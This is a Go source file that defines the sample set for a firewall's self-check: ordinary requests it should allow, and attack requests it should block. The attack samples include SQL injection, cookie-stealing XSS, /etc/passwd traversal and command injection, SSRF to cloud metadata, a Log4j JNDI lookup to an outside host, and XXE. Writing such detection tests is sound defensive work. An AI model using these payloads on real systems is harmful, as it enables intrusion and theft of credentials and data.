package app

// categoryOrdinary marks an ordinary request the built-in protection check
// expects to be allowed. Attack samples carry the attack class as their
// category instead.
const categoryOrdinary = "ordinary"

// protectionCheckSample is one maintained request the built-in protection
// check evaluates against an application's effective policy. Attack samples
// are harmless text: they are inspected offline by the same engine live
// traffic uses, never sent to the application and never executed. Every sample
// carries the same ordinary browser headers, so a catch comes from the attack
// itself and not from a missing-header rule.
type protectionCheckSample struct {
	Name        string
	Category    string
	Method      string
	Path        string
	ContentType string
	Body        string
}

// Expect reports the outcome the check expects: "block" for an attack sample
// and "allow" for an ordinary request.
func (s protectionCheckSample) Expect() string {
	if s.Category == categoryOrdinary {
		return "allow"
	}
	return "block"
}

// protectionCheckBrowserHeaders is the ordinary request context every sample
// carries. The values are static documentation text, never traffic.
func protectionCheckBrowserHeaders() map[string]string {
	return map[string]string{
		"Accept":          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
		"Accept-Language": "en-US,en;q=0.9",
		"Accept-Encoding": "gzip, deflate",
		"User-Agent":      "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
	}
}

// protectionCheckSamples is the maintained sample set: classic attack shapes a
// Block policy with the bundled managed signatures stops, and ordinary
// requests it must let through. Add an entry here only when its category and
// path are documentation text; nothing in this list ever reaches a network.
func protectionCheckSamples() []protectionCheckSample {
	return []protectionCheckSample{
		{Name: "sql_injection_quote", Category: "sql_injection", Method: "GET", Path: "/search?q=1%27%20OR%20%271%27%3D%271"},
		{Name: "sql_injection_union", Category: "sql_injection", Method: "GET", Path: "/search?q=1%20UNION%20SELECT%20username%2C%20password%20FROM%20users"},
		{Name: "xss_script", Category: "cross_site_scripting", Method: "GET", Path: "/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E"},
		{Name: "xss_attribute", Category: "cross_site_scripting", Method: "GET", Path: "/search?q=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"},
		{Name: "path_traversal", Category: "path_traversal", Method: "GET", Path: "/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd"},
		{Name: "command_injection", Category: "command_injection", Method: "GET", Path: "/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd"},
		{Name: "command_injection_pipe", Category: "command_injection", Method: "GET", Path: "/ping?host=127.0.0.1%20%7C%20whoami"},
		{Name: "local_file_inclusion", Category: "file_inclusion", Method: "GET", Path: "/view?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php"},
		{Name: "server_side_request_forgery", Category: "server_side_request_forgery", Method: "GET", Path: "/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"},
		{Name: "log4j_lookup", Category: "remote_code_execution", Method: "GET", Path: "/login?user=%24%7Bjndi%3Aldap%3A%2F%2Fexample.com%2Fa%7D"},
		{Name: "template_injection", Category: "template_injection", Method: "GET", Path: "/greet?name=%7B%7B7*7%7D%7D"},
		{
			Name: "xml_external_entity", Category: "xml_external_entity", Method: "POST", Path: "/api/xml", ContentType: "application/xml",
			Body: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
		},
		{Name: "ordinary_home", Category: categoryOrdinary, Method: "GET", Path: "/"},
		{Name: "ordinary_search_words", Category: categoryOrdinary, Method: "GET", Path: "/search?q=weather+today"},
		{Name: "ordinary_search_sentence", Category: categoryOrdinary, Method: "GET", Path: "/search?q=how+to+brew+better+coffee"},
		{Name: "ordinary_article", Category: categoryOrdinary, Method: "GET", Path: "/articles/2026/spring-garden-notes"},
		{Name: "ordinary_product_page", Category: categoryOrdinary, Method: "GET", Path: "/products/42?page=2&sort=price"},
		{
			Name: "ordinary_json_api", Category: categoryOrdinary, Method: "POST", Path: "/api/items", ContentType: "application/json",
			Body: "{\"name\":\"widget\",\"count\":3}",
		},
		{
			Name: "ordinary_form_post", Category: categoryOrdinary, Method: "POST", Path: "/contact", ContentType: "application/x-www-form-urlencoded",
			Body: "name=Ada&message=Hello+there",
		},
		{
			Name: "ordinary_comment", Category: categoryOrdinary, Method: "POST", Path: "/comments", ContentType: "application/json",
			Body: "{\"text\":\"Thanks for the clear explanation of how the gateway inspects requests.\"}",
		},
	}
}
